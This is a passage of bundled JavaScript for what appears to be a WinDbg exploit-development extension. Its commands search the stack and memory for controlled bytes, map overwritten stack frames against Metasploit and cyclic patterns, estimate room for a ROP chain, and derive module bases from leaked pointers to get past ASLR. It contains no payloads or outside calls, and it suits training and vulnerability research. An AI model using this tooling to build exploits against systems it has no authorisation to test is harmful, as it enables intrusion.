            const next = first.end < buffer.length ? buffer[first.end] : void 0;
            print(`First mismatch: ${next === void 0 ? "scan limit reached" : `${formatAddress(regs.sp + BigInt(first.end), pointerSize)} (${formatHexByte(next)})`}`);
            print(`DWORD aligned: ${(regs.sp + BigInt(first.start)) % BigInt(4) === BigInt(0) ? "yes" : "no"}`);
            print(`Usable DWORDs: ${Math.floor((first.end - first.start) / 4)}`);
          } else {
            info("No byte runs found in the searched stack window.");
          }
          info("Scope: current thread stack only; runs stop at StackBase or the configured scan limit.");
          info("Published run ranges for stackmap() as explicit control evidence in this debugger session.");
          return {
            command: "find_stack_bytes",
            args: options,
            success: true,
            findings: runs.map((run) => __spreadProps(__spreadValues({}, run), { address: regs.sp + BigInt(run.start), length: run.end - run.start })),
            warnings,
            errors: [],
            stats: { searchedBytes: searchBytes, results: runs.length }
          };
        }
        const offsets = findPattern(buffer, pattern, options.maxResults);
        section("Find Stack Bytes");
        info(`Start: ${formatAddress(regs.sp, pointerSize)} (${((_b = regs.spName) != null ? _b : "sp").toUpperCase()})`);
        if (bounds.base !== void 0) {
          info(`StackBase: ${formatAddress(bounds.base, pointerSize)}`);
        }
        if (bounds.limit !== void 0) {
          info(`StackLimit: ${formatAddress(bounds.limit, pointerSize)}`);
        }
        info(`Searched ${searchBytes} byte(s) in the current thread stack.`);
        table(
          [
            { key: "address", header: "Address", width: 18 },
            { key: "offset", header: "SP+Offset", width: 12 }
          ],
          offsets.map((offset) => ({
            address: formatAddress(regs.sp + BigInt(offset), pointerSize),
            offset: `0x${offset.toString(16).toUpperCase()}`
          }))
        );
        if (offsets.length === 0) {
          info("No byte matches found in the searched stack window.");
        }
        info("Scope: current thread stack only; this does not search heap, modules outside the stack window, or arbitrary process memory.");
        whyItMatters("Stack-local byte matches confirm whether your input landed near control data and help anchor overwrite offsets quickly.");
        return {
          command: "find_stack_bytes",
          args: options,
          success: true,
          findings: offsets.map((offset) => regs.sp + BigInt(offset)),
          warnings,
          errors: [],
          stats: {
            searchedBytes: searchBytes,
            results: offsets.length
          }
        };
      }
    };
  }

  // src/commands/find_mem_bytes.ts
  function findPattern2(buffer, pattern, maxResults) {
    const hits = [];
    if (pattern.length === 0 || buffer.length < pattern.length) {
      return hits;
    }
    const last = buffer.length - pattern.length;
    for (let i = 0; i <= last; i += 1) {
      let match = true;
      for (let j = 0; j < pattern.length; j += 1) {
        if (buffer[i + j] !== pattern[j]) {
          match = false;
          break;
        }
      }
      if (match) {
        hits.push(i);
        if (hits.length >= maxResults) {
          break;
        }
      }
    }
    return hits;
  }
  function readLargestWindow2(start, maxLength) {
    let low = 1;
    let high = maxLength;
    let best;
    while (low <= high) {
      const mid = low + Math.floor((high - low) / 2);
      try {
        const chunk = readMemory(start, mid);
        best = chunk;
        low = mid + 1;
      } catch (_error) {
        high = mid - 1;
      }
    }
    return best;
  }
  function scanReadableRange(start, length, pattern, maxResults) {
    const hits = [];
    const warnings = [];
    const chunkSize = 4096;
    const skipSize = 4096;
    let offset = 0;
    let scannedBytes = 0;
    let previousTail = new Uint8Array(0);
    let previousTailStart = start;
    while (offset < length && hits.length < maxResults) {
      const current = start + BigInt(offset);
      const remaining = length - offset;
      const requested = Math.min(chunkSize, remaining);
      let chunk;
      try {
        chunk = readMemory(current, requested);
      } catch (_error) {
        chunk = readLargestWindow2(current, requested);
        if (!chunk) {
          warnings.push(`Skipped unreadable range at ${formatAddress(current, getPointerSize())}.`);
          previousTail = new Uint8Array(0);
          offset += Math.min(skipSize, remaining);
          continue;
        }
        warnings.push(
          `Range at ${formatAddress(current, getPointerSize())} was only partially readable; scanned ${chunk.length} byte(s).`
        );
      }
      scannedBytes += chunk.length;
      const combined = new Uint8Array(previousTail.length + chunk.length);
      combined.set(previousTail, 0);
      combined.set(chunk, previousTail.length);
      const combinedBase = previousTailStart;
      const offsets = findPattern2(combined, pattern, maxResults - hits.length);
      for (const matchOffset of offsets) {
        const address = combinedBase + BigInt(matchOffset);
        if (address >= current) {
          hits.push(address);
        }
      }
      const tailLength = Math.min(pattern.length - 1, chunk.length);
      previousTail = tailLength > 0 ? chunk.slice(chunk.length - tailLength) : new Uint8Array(0);
      previousTailStart = current + BigInt(chunk.length - tailLength);
      offset += chunk.length;
    }
    return { hits, warnings, scannedBytes };
  }
  function createFindMemBytesCommand() {
    return {
      name: "find_mem_bytes",
      description: "Find byte sequence hits in an explicit live-memory range.",
      usage: "dx @$osed().find_mem_bytes(address, length, bytes, maxResults?)",
      examples: [
        'dx @$osed().find_mem_bytes(0x14800000, 0x16000, "43 43 43 43")',
        'dx @$osed().find_mem_bytes("14800000", 4096, "FF E4", 20)'
      ],
      schema: {
        address: { type: ["number", "string"], required: true },
        length: { type: "number", min: 1, max: 16777216, required: true },
        bytes: { type: "array", elementType: "number", required: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 }
      },
      execute(options) {
        const address = normalizeAddress(options.address);
        const length = options.length;
        const bytes = options.bytes;
        if (bytes.length === 0 || bytes.some((value) => !Number.isInteger(value) || value < 0 || value > 255)) {
          throw new Error("bytes must contain 0x00..0xFF integers.");
        }
        const pointerSize = getPointerSize();
        const pattern = Uint8Array.from(bytes);
        const scan = scanReadableRange(address, length, pattern, options.maxResults);
        section("Find Memory Bytes");
        info(`Start: ${formatAddress(address, pointerSize)}`);
        info(`Length: 0x${length.toString(16).toUpperCase()} (${length}) byte(s)`);
        table(
          [
            { key: "address", header: "Address", width: 18 },
            { key: "offset", header: "Base+Offset", width: 12 }
          ],
          scan.hits.map((hit) => ({
            address: formatAddress(hit, pointerSize),
            offset: `0x${(hit - address).toString(16).toUpperCase()}`
          }))
        );
        info(`Scanned ${scan.scannedBytes} readable byte(s) in the requested range.`);
        for (const warning of scan.warnings) {
          warn(warning);
        }
        if (scan.hits.length === 0) {
          info("No byte matches found in the searched memory range.");
        }
        info("Scope: explicit live-memory range only; this can search stack, heap, modules, or any readable region if you provide the correct address and length.");
        whyItMatters("Explicit live-memory searches let you confirm where controlled bytes landed without assuming they live in a module image or the current stack window.");
        return {
          command: "find_mem_bytes",
          args: options,
          success: true,
          findings: scan.hits,
          warnings: scan.warnings,
          errors: [],
          stats: {
            searchedBytes: length,
            readableBytes: scan.scannedBytes,
            results: scan.hits.length
          }
        };
      }
    };
  }

  // src/analysis/stackmap.ts
  var CALL_NEAR_REL32 = 232;
  var CALL_INDIRECT_FF = 255;
  var REPEATED_DATA_MIN_SLOTS = 8;
  function isCallInstruction(bytes) {
    if (bytes.length === 0) return false;
    if (bytes[0] === CALL_NEAR_REL32 && bytes.length >= 5) return true;
    if (bytes[0] === CALL_INDIRECT_FF && bytes.length >= 2) {
      const modrm = bytes[1];
      const reg = modrm >> 3 & 7;
      return reg === 2 || reg === 3;
    }
    return false;
  }
  function verifyCallSite(returnAddress, pointerSize) {
    const candidates2 = pointerSize === 8 ? [7, 6, 5, 3, 2] : [5, 6, 3, 2];
    for (const len of candidates2) {
      const callAddr = returnAddress - BigInt(len);
      const bytes = tryReadMemory(callAddr, len);
      if (bytes && isCallInstruction(bytes)) return true;
    }
    return false;
  }
  function matchPattern(value, haystacks) {
    const low = Number(value & BigInt(4294967295));
    const needle = decodeOffsetNeedle(low);
    const msfIdx = haystacks.msf.indexOf(needle);
    if (msfIdx >= 0) return { kind: "msf", offset: msfIdx };
    const cyclicIdx = haystacks.cyclic.indexOf(needle);
    if (cyclicIdx >= 0) return { kind: "cyclic", offset: cyclicIdx };
    return void 0;
  }
  function classifySlot(offset, address, value, pointerSize, sp, stackEnd, haystacks) {
    const slot = {
      offset,
      address,
      value,
      classification: "DATA",
      detail: "local / arg"
    };
    if (value === BigInt(0)) {
      slot.classification = "NULL";
      slot.detail = "frame boundary";
      return slot;
    }
    const pattern = matchPattern(value, haystacks);
    if (pattern) {
      slot.classification = "PATTERN";
      slot.patternKind = pattern.kind;
      slot.patternOffset = pattern.offset;
      slot.evidenceSource = "pattern";
      slot.confidence = "established";
      slot.detail = `${pattern.kind} offset ${pattern.offset}`;
      return slot;
    }
    if (value >= sp && value < stackEnd) {
      slot.classification = "SAVED_EBP";
      slot.detail = "points into stack";
      return slot;
    }
    const mod = findModuleByAddress(value);
    if (mod) {
      slot.module = mod.name;
      slot.moduleOffset = value - mod.base;
      const isCall = verifyCallSite(value, pointerSize);
      if (isCall) {
        slot.classification = "RET";
        slot.callSiteVerified = true;
        slot.detail = `${mod.name}+0x${slot.moduleOffset.toString(16).toUpperCase()} \u2190 CALL verified`;
      } else {
        slot.classification = "STALE_PTR";
        slot.callSiteVerified = false;
        slot.detail = `${mod.name}+0x${slot.moduleOffset.toString(16).toUpperCase()} (no CALL site)`;
      }
      return slot;
    }
    return slot;
  }
  function isRepeatedByteValue(value, pointerSize) {
    const byte = value & BigInt(255);
    for (let shift = 8; shift < pointerSize * 8; shift += 8) {
      if ((value >> BigInt(shift) & BigInt(255)) !== byte) return false;
    }
    return true;
  }
  function applyControlEvidence(slots, pointerSize) {
    const declaredRanges = getControlledStackRanges();
    for (const slot of slots) {
      if (slot.classification !== "DATA") continue;
      const range = controlledRangeForSlot(slot.address, pointerSize, declaredRanges);
      if (!range) continue;
      slot.classification = "CONTROLLED_DATA";
      slot.evidenceSource = range.source;
      slot.confidence = "established";
      slot.detail = range.detail;
    }
    for (let start = 0; start < slots.length; ) {
      const first = slots[start];
      if (first.classification !== "DATA" || !isRepeatedByteValue(first.value, pointerSize)) {
        start += 1;
        continue;
      }
      let end = start + 1;
      while (end < slots.length && slots[end].classification === "DATA" && slots[end].value === first.value && isRepeatedByteValue(slots[end].value, pointerSize)) {
        end += 1;
      }
      if (end - start >= REPEATED_DATA_MIN_SLOTS) {
        const word = pointerSize === 4 ? "DWORD" : "QWORD";
        for (let index = start; index < end; index += 1) {
          slots[index].classification = "LIKELY_CONTROLLED_DATA";
          slots[index].evidenceSource = "repeated_byte_run";
          slots[index].confidence = "inferred";
          slots[index].detail = `repeated ${word} run; ${end - start} slots; threshold=${REPEATED_DATA_MIN_SLOTS}`;
        }
      }
      start = end;
    }
  }
  function mapStack(sp, spName, ip, ipName, depth, patternLength) {
    const pointerSize = getPointerSize();
    const slotSize = pointerSize;
    const byteCount = depth * slotSize;
    const haystacks = {
      msf: generateMsfPattern(Math.min(patternLength, 20280)),
      cyclic: generateCyclicPattern(Math.max(patternLength, 2e4))
    };
    const stackEnd = sp + BigInt(byteCount) + BigInt(4096);
    const slots = [];
    for (let i = 0; i < depth; i++) {
      const slotAddr = sp + BigInt(i * slotSize);
      let value;
      try {
        value = readPointer(slotAddr, pointerSize);
      } catch (e) {
        break;
      }
      slots.push(classifySlot(i * slotSize, slotAddr, value, pointerSize, sp, stackEnd, haystacks));
    }
    applyControlEvidence(slots, pointerSize);
    const controlledCount = slots.filter(
      (s) => s.classification === "CONTROLLED_DATA"
    ).length;
    const likelyControlledCount = slots.filter((s) => s.classification === "LIKELY_CONTROLLED_DATA").length;
    const patternCount = slots.filter((s) => s.classification === "PATTERN").length;
    const liveFrames = slots.filter(
      (s) => s.classification === "RET" && s.callSiteVerified
    );
    const liveFrameCount = liveFrames.length;
    const firstLiveRet = slots.find(
      (s) => s.classification === "RET" && s.callSiteVerified
    );
    const firstLiveRetOffset = firstLiveRet == null ? void 0 : firstLiveRet.offset;
    const ropRoom = firstLiveRetOffset != null ? firstLiveRetOffset : byteCount;
    const overwrittenFrames = [];
    let seenPattern = false;
    for (const slot of slots) {
      if (slot.classification === "PATTERN") {
        seenPattern = true;
        continue;
      }
      if (seenPattern && slot.classification === "RET" && slot.callSiteVerified) {
        break;
      }
      if (seenPattern && slot.classification === "STALE_PTR" && slot.module) {
        if (!overwrittenFrames.includes(slot.module)) {
          overwrittenFrames.push(slot.module);
        }
      }
    }
    return {
      sp,
      spName,
      ip,
      ipName,
      pointerSize,
      slots,
      controlledCount,
      likelyControlledCount,
      patternCount,
      liveFrameCount,
      firstLiveRetOffset,
      ropRoom,
      overwrittenFrames
    };
  }

  // src/commands/stackmap.ts
  function createStackmapCommand() {
    return {
      name: "stackmap",
      description: "Maps the call stack at crash time with pattern, explicit-control, and repeated-data evidence separated.",
      usage: "dx @$osed().stackmap(depth?, patternLength?)",
      examples: [
        "dx @$osed().stackmap()",
        "dx @$osed().stackmap(128)",
        "dx @$osed().stackmap(64, 20000)"
      ],
      schema: {
        depth: { type: "number", min: 8, max: 512, default: 64 },
        patternLength: { type: "number", min: 256, max: 1e5, default: 1e4 }
      },
      execute(options) {
        var _a, _b;
        const pointerSize = getPointerSize();
        const regs = readRegisters(pointerSize);
        const depth = options.depth;
        const patternLength = options.patternLength;
        if (regs.sp === void 0) {
          error("Stack pointer is unavailable.");
          return {
            command: "stackmap",
            args: options,
            success: false,
            findings: [],
            warnings: [],
            errors: ["Stack pointer is unavailable."]
          };
        }
        const result3 = mapStack(
          regs.sp,
          (_a = regs.spName) != null ? _a : pointerSize === 8 ? "RSP" : "ESP",
          regs.ip,
          (_b = regs.ipName) != null ? _b : pointerSize === 8 ? "RIP" : "EIP",
          depth,
          patternLength
        );
        renderStackMap(result3);
        return {
          command: "stackmap",
          args: options,
          success: true,
          findings: [serializeResult(result3)],
          warnings: [],
          errors: []
        };
      }
    };
  }
  function renderStackMap(result3) {
    var _a, _b, _c;
    const { pointerSize, slots, spName } = result3;
    const ipLabel = (_a = result3.ipName) != null ? _a : pointerSize === 8 ? "RIP" : "EIP";
    const spLabel = spName.toUpperCase();
    section("CALL STACK MAP");
    info(
      `${ipLabel}: ${result3.ip !== void 0 ? formatAddress(result3.ip, pointerSize) : "n/a"} \xB7 ${spLabel}: ${formatAddress(result3.sp, pointerSize)} \xB7 ${slots.length} slots mapped`
    );
    const collapseThreshold = 4;
    let i = 0;
    const rows = [];
    while (i < slots.length) {
      const slot = slots[i];
      if (slot.classification === "PATTERN" || slot.classification === "CONTROLLED_DATA" || slot.classification === "LIKELY_CONTROLLED_DATA") {
        let runEnd = i + 1;
        while (runEnd < slots.length && slots[runEnd].classification === slot.classification) {
          runEnd++;
        }
        const runLength = runEnd - i;
        if (runLength <= collapseThreshold) {
          for (let j = i; j < runEnd; j++) {
            rows.push(formatSlotRow(slots[j], spLabel, pointerSize));
          }
        } else {
          rows.push(formatSlotRow(slots[i], spLabel, pointerSize));
          rows.push(formatSlotRow(slots[i + 1], spLabel, pointerSize));
          const firstOffset = slots[i].patternOffset;
          const lastOffset = slots[runEnd - 1].patternOffset;
          const kind = (_c = (_b = slots[i].patternKind) != null ? _b : slots[i].evidenceSource) != null ? _c : "data";
          rows.push({
            Offset: "\xB7\xB7\xB7",
            Address: "",
            Value: "",
            Class: `${slot.classification} \xD7${runLength - 3}`,
            Detail: firstOffset !== void 0 && lastOffset !== void 0 ? `contiguous, ${kind} ${firstOffset}\u2013${lastOffset}` : `contiguous, ${kind}`
          });
          rows.push(formatSlotRow(slots[runEnd - 1], spLabel, pointerSize));
        }
        i = runEnd;
      } else {
        rows.push(formatSlotRow(slot, spLabel, pointerSize));
        i++;
      }
    }
    table(
      [
        { key: "Offset", header: "Offset", width: 12 },
        { key: "Address", header: "Address", width: pointerSize === 8 ? 18 : 10 },
        { key: "Value", header: "Value", width: pointerSize === 8 ? 18 : 10 },
        { key: "Class", header: "Class", width: 12 },
        { key: "Detail", header: "Detail" }
      ],
      rows
    );
    section("SUMMARY");
    info(`Controlled slots: ${result3.controlledCount} (declared)`);
    info(`Likely controlled slots: ${result3.likelyControlledCount} (repeated-byte heuristic)`);
    info(`Pattern-derived slots: ${result3.patternCount}`);
    info(`Live frames (CALL verified): ${result3.liveFrameCount}`);
    info(
      `ROP room: ${result3.ropRoom} bytes${result3.firstLiveRetOffset !== void 0 ? ` (before first live RET at ${spLabel}+0x${result3.firstLiveRetOffset.toString(16).toUpperCase()})` : " (no live RET found in scan range)"}`
    );
    if (result3.overwrittenFrames.length > 0) {
      info(`Overwritten frames: ${result3.overwrittenFrames.join(" \u2192 ")}`);
    }
    section("CHAIN ENTRY");
    const firstControlled = slots.find((s) => s.classification === "PATTERN");
    const firstLiveRet = slots.find(
      (s) => s.classification === "RET" && s.callSiteVerified
    );
    if (firstControlled) {
      info(
        `First controlled: ${spLabel}+0x${firstControlled.offset.toString(16).toUpperCase()} (${firstControlled.patternKind} offset ${firstControlled.patternOffset})`
      );
    } else {
      info("No pattern bytes found on the stack.");
    }
    if (firstLiveRet) {
      info(
        `First intact frame: ${spLabel}+0x${firstLiveRet.offset.toString(16).toUpperCase()} (${firstLiveRet.module}+0x${firstLiveRet.moduleOffset.toString(16).toUpperCase()})`
      );
    }
    if (firstControlled && result3.ropRoom > 0) {
      info(
        `Recommendation: ${result3.ropRoom} bytes available at ${spLabel} for inline chain or stage-one pivot`
      );
    }
  }
  function formatSlotRow(slot, spLabel, pointerSize) {
    return {
      Offset: `${spLabel}+0x${slot.offset.toString(16).toUpperCase().padStart(2, "0")}`,
      Address: formatAddress(slot.address, pointerSize),
      Value: formatAddress(slot.value, pointerSize),
      Class: slot.classification + (slot.callSiteVerified ? " \u2713" : ""),
      Detail: slot.detail
    };
  }
  function serializeResult(result3) {
    const ps = result3.pointerSize;
    return {
      sp: formatAddress(result3.sp, ps),
      spName: result3.spName,
      ip: result3.ip !== void 0 ? formatAddress(result3.ip, ps) : void 0,
      ipName: result3.ipName,
      pointerSize: ps,
      slotCount: result3.slots.length,
      controlledCount: result3.controlledCount,
      likelyControlledCount: result3.likelyControlledCount,
      patternCount: result3.patternCount,
      liveFrameCount: result3.liveFrameCount,
      firstLiveRetOffset: result3.firstLiveRetOffset,
      ropRoom: result3.ropRoom,
      overwrittenFrames: result3.overwrittenFrames,
      slots: result3.slots.map((slot) => ({
        offset: slot.offset,
        address: formatAddress(slot.address, ps),
        value: formatAddress(slot.value, ps),
        classification: slot.classification,
        detail: slot.detail,
        patternKind: slot.patternKind,
        patternOffset: slot.patternOffset,
        module: slot.module,
        moduleOffset: slot.moduleOffset !== void 0 ? `0x${slot.moduleOffset.toString(16).toUpperCase()}` : void 0,
        callSiteVerified: slot.callSiteVerified,
        evidenceSource: slot.evidenceSource,
        confidence: slot.confidence
      }))
    };
  }

  // src/core/leak_evidence.ts
  function classifyPointer(value, pointerSize, findModule, inspectMemory) {
    if (value === BigInt(0)) return { value, pointerSize, provenance: "debugger_observed", kind: "null" };
    const module = findModule(value);
    const memory = inspectMemory(value);
    if (module) return { value, pointerSize, provenance: "debugger_observed", kind: "module_pointer", module: { name: module.name, rva: value - module.base, aslr: module.aslr }, memory };
    const kind = memory.source === "unavailable" || memory.state === "unknown" ? "unknown" : memory.state === "free" ? "unmapped" : memory.state === "reserve" ? "reserved" : "memory_pointer";
    return { value, pointerSize, provenance: "debugger_observed", kind, memory };
  }
  function extractHexPointers(text, pointerSize) {
    const minimumDigits = pointerSize === 8 ? 8 : 6;
    const maximumDigits = pointerSize * 2;
    const expression = new RegExp(`(?:0x)?[0-9a-fA-F]{${minimumDigits},${maximumDigits}}`, "g");
    const values = [];
    const seen = /* @__PURE__ */ new Set();
    for (const match of text.matchAll(expression)) {
      const token = match[0];
      const value = BigInt(token.startsWith("0x") || token.startsWith("0X") ? token : `0x${token}`);
      const key2 = value.toString();
      if (!seen.has(key2)) {
        seen.add(key2);
        values.push(value);
      }
    }
    return values;
  }
  function deriveModuleBase(pointer, rva, pointerSize, findModule) {
    if (rva > pointer) {
      return {
        pointer,
        rva,
        pointerSize,
        alignmentPlausible: false,
        moduleMatched: false,
        provenance: "leak_derived",
        reason: "RVA exceeds the observed pointer."
      };
    }
    const base = pointer - rva;
    const module = findModule(pointer);
    const moduleMatched = module !== void 0 && module.base === base && pointer - module.base === rva;
    return {
      pointer,
      rva,
      base,
      pointerSize,
      alignmentPlausible: (base & BigInt(4095)) === BigInt(0),
      moduleMatched,
      module: moduleMatched && module ? { name: module.name, base: module.base, aslr: module.aslr } : void 0,
      provenance: "leak_derived",
      reason: moduleMatched ? void 0 : "Calculated base does not match a loaded module in the current target."
    };
  }

  // src/commands/leak.ts
  var MAX_SCAN_BYTES = 65536;
  var MAX_ANALYZE_CHARS = 65536;
  function readPointerFromBytes(bytes, pointerSize) {
    let value = BigInt(0);
    for (let index = 0; index < pointerSize; index += 1) {
      value |= BigInt(bytes[index]) << BigInt(index * 8);
    }
    return value;
  }
  function classificationLabel(result3) {
    var _a;
    if (result3.kind === "module_pointer" && result3.module) {
      return `${(_a = result3.module.name.split(/[\\/]/).pop()) != null ? _a : result3.module.name}+0x${result3.module.rva.toString(16).toUpperCase()}`;
    }
    if (result3.kind === "memory_pointer") return "Mapped memory";
    if (result3.kind === "reserved") return "Reserved memory";
    if (result3.kind === "unmapped") return "Unmapped";
    if (result3.kind === "null") return "Null";
    return "Unknown";
  }
  function createLeakClassifyCommand() {
    return {
      name: "leak_classify",
      description: "Classify a pointer value without dereferencing it.",
      usage: "dx @$osed().leak_classify(value)",
      examples: ["dx @$osed().leak_classify(0x76A31240)"],
      schema: { value: { type: ["number", "string"], required: true } },
      execute(options) {
        var _a;
        const pointerSize = getPointerSize();
        const value = normalizeAddress(options.value);
        const result3 = classifyPointer(value, pointerSize, findModuleByAddress, memoryRegion);
        section("POINTER CLASSIFICATION");
        print("VALUE");
        print("  Address: " + formatAddress(value, pointerSize));
        print("  Architecture: " + (pointerSize === 4 ? "x86" : "x64"));
        print("  Pointer width: " + String(pointerSize * 8) + " bits");
        if (result3.module || result3.memory) print("TARGET");
        print("  Classification: " + (result3.kind === "module_pointer" ? "Loaded module" : result3.kind === "memory_pointer" ? "Mapped memory" : result3.kind === "reserved" ? "Reserved memory" : result3.kind === "unmapped" ? "Unmapped" : result3.kind === "null" ? "Null pointer" : "Unknown"));
        if (result3.module) {
          print("  Module: " + ((_a = result3.module.name.split(/[\\\\/]/).pop()) != null ? _a : result3.module.name));
          print("  Module RVA: 0x" + result3.module.rva.toString(16).toUpperCase().padStart(pointerSize * 2, "0"));
          print("  ASLR: " + result3.module.aslr);
        }
        if (result3.memory) {
          print("  State: " + (result3.memory.state === "commit" ? "MEM_COMMIT" : result3.memory.state === "reserve" ? "MEM_RESERVE" : result3.memory.state === "free" ? "MEM_FREE" : "unknown"));
          print("  Type: " + (result3.memory.regionType === "unknown" ? "unknown" : "MEM_" + result3.memory.regionType.toUpperCase()));
          print("  Protection: " + (result3.memory.raw.protection === void 0 ? "unknown" : decodeProtectValue(result3.memory.raw.protection).name));
          print("  Executable: " + (result3.memory.executable === true ? "Yes" : result3.memory.executable === false ? "No" : "Unknown"));
        }
        print("PROVENANCE");
        print("  " + result3.provenance);
        print("ASSESSMENT");
        print(result3.kind === "module_pointer" ? "  Valid pointer into a loaded module." : result3.kind === "null" ? "  Null pointer." : result3.kind === "memory_pointer" ? "  Address resolves to committed memory." : result3.kind === "reserved" ? "  Address is reserved but not committed." : result3.kind === "unmapped" ? "  Address does not resolve to mapped memory." : "  Memory state could not be established.");
        print("  No information disclosure established.");
        return { command: "leak_classify", args: options, success: true, findings: [result3], warnings: [], errors: [] };
      }
    };
  }
  function createLeakScanCommand() {
    return {
      name: "leak_scan",
      description: "Find pointer-sized candidates in an explicitly bounded memory range.",
      usage: "dx @$osed().leak.scan(address, length?)",
      examples: ["dx @$osed().leak.scan(0x0014DD28, 0x400)"],
      schema: {
        address: { type: ["number", "string"], required: true },
        length: { type: "number", min: 1, max: MAX_SCAN_BYTES, default: 1024 }
      },
      execute(options) {
        const pointerSize = getPointerSize();
        const address = normalizeAddress(options.address);
        const length = options.length;
        const rows = [];
        const warnings = [];
        let unreadable = 0;
        for (let offset = 0; offset + pointerSize <= length; offset += pointerSize) {
          const source = address + BigInt(offset);
          const bytes = tryReadMemory(source, pointerSize);
          if (!bytes) {
            unreadable++;
            continue;
          }
          const value = readPointerFromBytes(bytes, pointerSize);
          if (value === BigInt(0)) continue;
          const result3 = classifyPointer(value, pointerSize, findModuleByAddress, memoryRegion);
          if (result3.kind === "module_pointer" || result3.kind === "memory_pointer") {
            rows.push({ source, value, result: result3 });
          }
        }
        if (unreadable > 0) warnings.push(`${unreadable} pointer-sized cells could not be read.`);
        const modulePointers = rows.filter((row) => row.result.kind === "module_pointer").length;
        const aslrPointers = rows.filter((row) => {
          var _a;
          return ((_a = row.result.module) == null ? void 0 : _a.aslr) === "enabled";
        }).length;
        section("POINTER CANDIDATES");
        table(
          [
            { key: "source", header: "Source", width: pointerSize === 8 ? 18 : 12 },
            { key: "value", header: "Value", width: pointerSize === 8 ? 18 : 12 },
            { key: "target", header: "Target", width: 34 },
            { key: "aslr", header: "ASLR", width: 8 }
          ],
          rows.map((row) => {
            var _a, _b, _c;
            return {
              source: formatAddress(row.source, pointerSize),
              value: formatAddress(row.value, pointerSize),
              target: classificationLabel(row.result),
              aslr: (_c = (_b = (_a = row.result.module) == null ? void 0 : _a.aslr) == null ? void 0 : _b.toUpperCase()) != null ? _c : "n/a"
            };
          })
        );
        section("SUMMARY");
        print(`  Pointer-sized cells examined: ${Math.floor(length / pointerSize)}`);
        print(`  Module pointers: ${modulePointers}`);
        print(`  Potential ASLR disclosures: ${aslrPointers}`);
        section("PROVENANCE");
        print("  debugger_observed");
        print("  No externally observable disclosure established.");
        return { command: "leak_scan", args: options, success: true, findings: rows, warnings, errors: [], stats: { examined: Math.floor(length / pointerSize), candidates: rows.length, modulePointers, aslrPointers, unreadable } };
      }
    };
  }
  function createLeakAnalyzeCommand() {
    return {
      name: "leak_analyze",
      description: "Extract and classify hexadecimal pointer candidates from supplied output text.",
      usage: "dx @$osed().leak.analyze(text)",
      examples: ['dx @$osed().leak.analyze("Error processing request at 76A31240")'],
      schema: { text: { type: "string", required: true } },
      execute(options) {
        const text = options.text;
        if (text.length > MAX_ANALYZE_CHARS) throw new Error(`Text exceeds the ${MAX_ANALYZE_CHARS}-character analysis limit.`);
        const pointerSize = getPointerSize();
        const values = extractHexPointers(text, pointerSize);
        const findings = values.map((value) => __spreadProps(__spreadValues({}, classifyPointer(value, pointerSize, findModuleByAddress, memoryRegion)), {
          provenance: "leak_derived"
        }));
        const modulePointers = findings.filter((finding) => finding.kind === "module_pointer").length;
        const aslrPointers = findings.filter((finding) => {
          var _a;
          return ((_a = finding.module) == null ? void 0 : _a.aslr) === "enabled";
        }).length;
        section("OUTPUT POINTER ANALYSIS");
        table(
          [
            { key: "value", header: "Value", width: pointerSize === 8 ? 18 : 12 },
            { key: "target", header: "Target", width: 34 },
            { key: "aslr", header: "ASLR", width: 8 }
          ],
          findings.map((finding) => {
            var _a, _b, _c;
            return {
              value: formatAddress(finding.value, pointerSize),
              target: classificationLabel(finding),
              aslr: (_c = (_b = (_a = finding.module) == null ? void 0 : _a.aslr) == null ? void 0 : _b.toUpperCase()) != null ? _c : "n/a"
            };
          })
        );
        section("PROVENANCE");
        print("  leak_derived (parsed from supplied text)");
        print("  Attacker observability and exploit usability are not established.");
        return { command: "leak_analyze", args: options, success: true, findings, warnings: [], errors: [], stats: { extracted: values.length, modulePointers, aslrPointers } };
      }
    };
  }
  function createLeakBaseCommand() {
    return {
      name: "leak_base",
      description: "Derive and validate a module base from an observed pointer and known RVA.",
      usage: "dx @$osed().leak.base(pointer, rva)",
      examples: ["dx @$osed().leak.base(0x76A31240, 0x1240)"],
      schema: { pointer: { type: ["number", "string"], required: true }, rva: { type: ["number", "string"], required: true } },
      execute(options) {
        var _a, _b, _c;
        const pointerSize = getPointerSize();
        const result3 = deriveModuleBase(normalizeAddress(options.pointer), normalizeAddress(options.rva), pointerSize, findModuleByAddress);
        section("LEAKED POINTER");
        print(`  Address: ${formatAddress(result3.pointer, pointerSize)}`);
        print(`  Known RVA: 0x${result3.rva.toString(16).toUpperCase()}`);
        section("CALCULATED BASE");
        print(`  ${result3.base === void 0 ? "unavailable" : formatAddress(result3.base, pointerSize)}`);
        section("VALIDATION");
        print(`  PE alignment: ${result3.alignmentPlausible ? "plausible" : "not plausible"}`);
        print(`  Module mapping: ${result3.moduleMatched ? `matched (${(_b = (_a = result3.module) == null ? void 0 : _a.name.split(/[\\/]/).pop()) != null ? _b : "module"})` : "not matched in current target"}`);
        if (result3.reason) print(`  Note: ${result3.reason}`);
        section("PROVENANCE");
        print("  leak_derived");
        print("  Exploit usability is not established.");
        return { command: "leak_base", args: options, success: result3.base !== void 0, findings: [result3], warnings: result3.moduleMatched ? [] : ["Calculated base is not validated against a loaded module in the current target."], errors: result3.base === void 0 ? [(_c = result3.reason) != null ? _c : "Unable to calculate a base."] : [] };
      }
    };
  }
  function createLeakCommands() {
    return [createLeakClassifyCommand(), createLeakScanCommand(), createLeakAnalyzeCommand(), createLeakBaseCommand()];
  }

  // src/commands/rop_prove.ts
  var USAGE = 'rop.prove("guided"|"observe", chain?, api?, checkDep?)';
  function optionalString(value, name) {
    if (value === void 0 || value === null || value === "") return void 0;
    if (typeof value !== "string") throw new Error(`${name} must be a string. Usage: ${USAGE}`);
    return value.trim() || void 0;
  }
  function optionalFlag(value, name) {
    if (value === void 0 || value === null || value === "") return false;
    const text = String(value).toLowerCase();
    if (text === "true" || text === "1") return true;
    if (text === "false" || text === "0") return false;
    throw new Error(`${name} must be true or false.`);
  }
  function chainWords(value) {
    const text = optionalString(value, "chain");
    if (text === void 0) return void 0;
    const words2 = text.split(/\s+/).map((word) => word.replace(/`/g, ""));
    const invalid = words2.find((word) => !/^(0x)?[0-9a-f]{1,16}$/i.test(word));
    if (invalid !== void 0) throw new Error(`Chain word "${invalid}" is not a hex value. Separate words with spaces.`);
    return words2.join(" ");
  }
  function commandOptions(args) {
    if (args.length === 0) return void 0;
    if (isPlainObject(args[0])) return args[0];
    const first = typeof args[0] === "string" ? args[0].trim().toLowerCase() : void 0;
    switch (first) {
      case "status":
      case "history":
        return { action: first };
      case "cancel":
